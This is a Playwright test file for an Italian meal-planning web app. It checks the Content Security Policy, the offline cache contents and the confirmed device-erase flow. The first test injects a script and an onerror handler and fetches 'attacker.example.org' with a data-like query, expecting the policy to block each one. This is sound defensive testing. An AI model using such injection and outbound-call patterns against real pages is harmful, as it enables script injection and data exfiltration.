import { expect, test, type Page } from "@playwright/test";
import { backupWith, note } from "./support/backup-file";

/** Every breach of the security policy the browser reports while the page runs. */
async function watchViolations(page: Page): Promise<() => Promise<string[]>> {
  await page.addInitScript(() => {
    const seen: string[] = [];
    (globalThis as unknown as { __violations: string[] }).__violations = seen;
    document.addEventListener("securitypolicyviolation", (e) => seen.push(`${e.effectiveDirective} ${e.blockedURI}`));
  });
  return () => page.evaluate(() => (globalThis as unknown as { __violations: string[] }).__violations);
}

test("the app runs under its strict policy without breaking it, and the policy stops injected code and unknown hosts", async ({ page }) => {
  const violations = await watchViolations(page);
  const response = await page.goto("/");
  expect(response?.headers()["content-security-policy"]).toContain("script-src 'self';");
  for (const path of ["/foods", "/plan", "/shopping", "/progress", "/settings", "/account", "/"]) {
    await page.goto(path);
    await expect(page.getByRole("heading", { level: 1 }).first()).toBeVisible();
    expect(await violations(), path).toEqual([]);
  }

  const result = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "globalThis.__injected = true";
    document.body.append(script);
    const image = document.createElement("img");
    image.setAttribute("onerror", "globalThis.__injected = true");
    image.src = "/no-such-picture";
    document.body.append(image);
    const reach = (url: string) => fetch(url, { mode: "no-cors" }).then(() => "sent", () => "refused");
    const hosts = await Promise.all([reach("https://attacker.example.org/?d=1"), reach("https://another-project.supabase.co/rest/v1/")]);
    return { injected: (globalThis as { __injected?: boolean }).__injected === true, hosts };
  });
  expect(result).toEqual({ injected: false, hosts: ["refused", "refused"] });
  expect((await violations()).some((v) => v.startsWith("script-src"))).toBe(true);
});

test("the offline cache holds the files of the app and nothing of the person", async ({ page }) => {
  await page.goto("/");
  await page.evaluate(() => navigator.serviceWorker.ready);
  const paths = await page.evaluate(async () => {
    const found: string[] = [];
    for (const name of await caches.keys()) for (const request of await (await caches.open(name)).keys()) found.push(request.url);
    return found;
  });
  expect(paths.length).toBeGreaterThan(10);
  const origin = new URL(page.url()).origin;
  expect(paths.filter((url) => !url.startsWith(`${origin}/`))).toEqual([]);
});

test("erasing the device asks first, then leaves it as new", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await page.goto("/settings/restore");
  await page.locator('input[type="file"]').setInputFiles({ name: "b.json", mimeType: "application/json", buffer: backupWith([note(1, "private note"), note(2, "other")]) });
  await page.getByRole("button", { name: "Unisci", exact: true }).click();
  await expect(page.getByText(/Aggiunti/)).toBeVisible();

  await page.goto("/settings");
  await page.getByText("Dati", { exact: true }).click();
  await page.getByText("Cancella tutto da questo dispositivo", { exact: true }).click();
  await page.getByRole("button", { name: "Cancella tutto…" }).click();
  const confirm = page.getByRole("button", { name: "Sì, cancella tutto" });
  await expect(confirm).toBeVisible();
  await confirm.scrollIntoViewIfNeeded();
  if (process.env["E2E_SHOTS"]) await page.screenshot({ path: `${process.env["E2E_SHOTS"]}/settings-erase-${test.info().project.name}.png`, fullPage: true });
  for (const button of [confirm, page.getByRole("button", { name: "Annulla" })]) expect((await button.boundingBox())?.height).toBeGreaterThanOrEqual(44);
  expect(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth)).toBe(false);

  await page.getByRole("button", { name: "Annulla" }).click();
  await expect(confirm).toHaveCount(0);
  await page.getByRole("button", { name: "Cancella tutto…" }).click();
  await confirm.click();
  await expect(page).toHaveURL("/");
  await expect(page.getByRole("heading", { level: 1 }).first()).toBeVisible();

  await page.goto("/settings");
  await page.getByText("Dati", { exact: true }).click();
  await expect(page.locator("dt", { hasText: "Record su questo dispositivo" }).locator("xpath=following-sibling::dd[1]")).toHaveText("0");
  expect(errors).toEqual([]);
});
